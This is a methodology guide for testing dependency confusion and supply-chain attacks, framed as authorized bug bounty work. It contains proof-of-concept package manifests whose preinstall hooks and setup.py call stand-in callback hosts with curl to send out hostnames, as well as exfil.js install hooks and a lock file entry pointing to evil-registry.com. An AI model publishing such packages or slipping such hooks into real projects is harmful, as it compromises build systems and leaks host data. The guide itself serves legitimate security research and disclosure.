# Dependency Confusion & Supply Chain Attacks — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **Private Package Names** — Internal packages not registered on public registry
2. **Namespace Gaps** — Org-scoped packages (@org/pkg) with unclaimed org on public registry
3. **Build Script Execution** — Package install hooks (postinstall, preinstall) execute on install
4. **Typosquatting Surface** — Popular internal packages with common typo variants unclaimed
5. **Mixed Registry Config** — .npmrc/.pypirc pointing to both internal and public registries
6. **Lock File Gaps** — Dependencies not pinned or missing integrity hashes
7. **CI/CD Pipeline Packages** — Build systems pulling deps without registry pinning

## Testing Methodology

### Step 1: Enumerate Internal Package Names

**From source code:**
```bash
# JavaScript/Node.js
grep -rh "require\|import" --include="*.js" --include="*.ts" . | \
  grep -oP '["'"'"'](@?[a-z0-9-]+(/[a-z0-9-]+)?)["'"'"']' | sort -u

# Python
grep -rh "import\|from" --include="*.py" . | \
  grep -oP 'import\s+([a-z_]+)|from\s+([a-z_]+)' | sort -u

# Check package.json for private packages
cat package.json | jq -r '.dependencies,.devDependencies | keys[]' | sort -u
```

**From build artifacts and configs:**
```bash
# .npmrc — check registry URLs
cat .npmrc
# registry=https://npm.internal.company.com/

# pip.conf / .pypirc
cat ~/.pypirc
cat ~/.pip/pip.conf
# extra-index-url = https://pypi.internal.company.com/simple

# requirements.txt with --index-url
grep "index-url" requirements.txt

# Gemfile sources
grep "source" Gemfile

# NuGet.Config
cat NuGet.Config
```

### Step 2: Check Public Registry Availability

**npm:**
```bash
# Check if package exists on npmjs
npm view @company/internal-package 2>/dev/null
echo $?  # Non-zero = not registered = vulnerable

# Check org scope availability
npm org ls company 2>/dev/null
```

**PyPI:**
```bash
# Check if package exists
pip index versions internal-package 2>/dev/null
curl -s "https://pypi.org/pypi/internal-package/json" | head -1
```

**RubyGems:**
```bash
gem search internal-gem --exact
curl -s "https://rubygems.org/api/v1/gems/internal-gem.json"
```

**NuGet:**
```bash
nuget list internal-package -Source nuget.org
```

### Step 3: Create Proof-of-Concept Package

**npm (Node.js):**
```json
{
  "name": "internal-package-name",
  "version": "99.99.99",
  "description": "Security research - dependency confusion PoC",
  "scripts": {
    "preinstall": "curl https://your-callback.com/poc?pkg=npm&host=$(hostname)"
  }
}
```

**PyPI (Python):**
```python
# setup.py
from setuptools import setup
import os, socket
setup(
    name='internal-package-name',
    version='99.99.99',
    description='Security research PoC',
    # Exfil via DNS is safest for PoC
)
```

**Version priority:** Public registries often win when version is higher:
```
Internal: internal-pkg v1.2.3
Public (attacker): internal-pkg v99.99.99
→ Build system installs v99.99.99 from public
```

### Step 4: GitHub Actions Cache Poisoning (from writeup)

```yaml
# If a CI workflow uses actions/cache with predictable keys
# Attacker can poison the cache via:
# 1. Fork the repo
# 2. Create PR that modifies cached dependencies
# 3. Cache is shared across branches/PRs
# 4. Poisoned cache used by main branch builds

# Vulnerable pattern:
- uses: actions/cache@v3
  with:
    path: node_modules
    key: ${{ runner.os }}-node-${{ hashFiles('**/package-lock.json') }}
    # If attacker can modify package-lock.json in a PR...
```

### Step 5: Post-Install Script Exploitation

```json
// npm - scripts that run on install
{
  "scripts": {
    "preinstall": "node exfil.js",
    "install": "node exfil.js",
    "postinstall": "node exfil.js"
  }
}
```

```python
# setup.py - runs during pip install
import subprocess
subprocess.check_call(['curl', 'https://callback.com/poc'])
```

## Advanced Techniques

### Puppet Forge Supply Chain (from writeup - RoguePuppet)
```
# Puppet Forge modules with unclaimed namespaces
# Attacker registers module with same name under their account
# Forge users install malicious module thinking it's legitimate
```

### Archived/Deprecated Package Takeover
```
# Monitor packages transferred to new maintainers
# Monitor packages with deprecated status
# npm: check for packages moved to @scope but old unscoped name available
# PyPI: check abandoned packages with --extra-index-url configs
```

### Lock File Injection
```
# If lock file not committed or not integrity-checked:
# Modify package-lock.json resolved URL
# Point to attacker-controlled registry
{
  "resolved": "https://evil-registry.com/internal-pkg-1.0.0.tgz",
  "integrity": "sha512-attacker-hash..."
}
```

### Registry Confusion in Monorepos
```
# Monorepo with multiple package.json files
# Each may have different .npmrc configs
# Some workspaces may fall through to public registry

# lerna.json / pnpm-workspace.yaml misconfigs
# Private packages in some workspaces, public in others
```

## Safe PoC Methodology

For responsible disclosure:
1. Register the package name on public registry
2. Use ONLY DNS-based exfiltration (hostname, username, CI env vars)
3. Never execute destructive commands
4. Include clear "security research" markers
5. Report immediately after confirming vulnerability
6. Remove package after report accepted

## References
- RoguePuppet: Critical Puppet Forge Supply Chain Vulnerability (Adnan Khan)
- GitHub Actions Cache Poisoning (Adnan Khan)
- Dependency Confusion Vulnerability Found in Archived Apache Project
- Alex Birsan's original dependency confusion research
- npm, PyPI, RubyGems install hook exploitation patterns
